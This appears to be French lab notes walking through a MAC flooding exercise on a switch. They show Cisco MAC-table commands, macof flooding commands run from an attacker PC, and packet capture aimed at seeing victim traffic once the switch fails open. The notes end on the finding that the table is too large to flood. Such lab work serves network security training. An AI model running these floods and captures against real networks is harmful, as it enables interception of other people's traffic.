### 1) État initial côté switch
- Afficher la table MAC pour le point de départ:  
  - `show mac address-table dynamic` 
  - `show mac address-table count`

### 2) Lancer le flood MAC
- Sur le PC attaquant RED, exécuter:  
  - `macof -i eth0 -x 1`
- Variante plus douce pour observer la montée:  
  - `macof -i eth0 -s 1000`

### 3) Sniffer le trafic victime
- Démarrer la capture sur l’attaquant avant/pendant l’attaque (Wireshark ou tcpdump -i eth0).  
- Repérer des trames destinées à la victime reçues par l’attaquant, signe de diffusion type concentrateur lors du fail‑open.

### 4) Se rendre compte que la table mac est trop grande pour être flood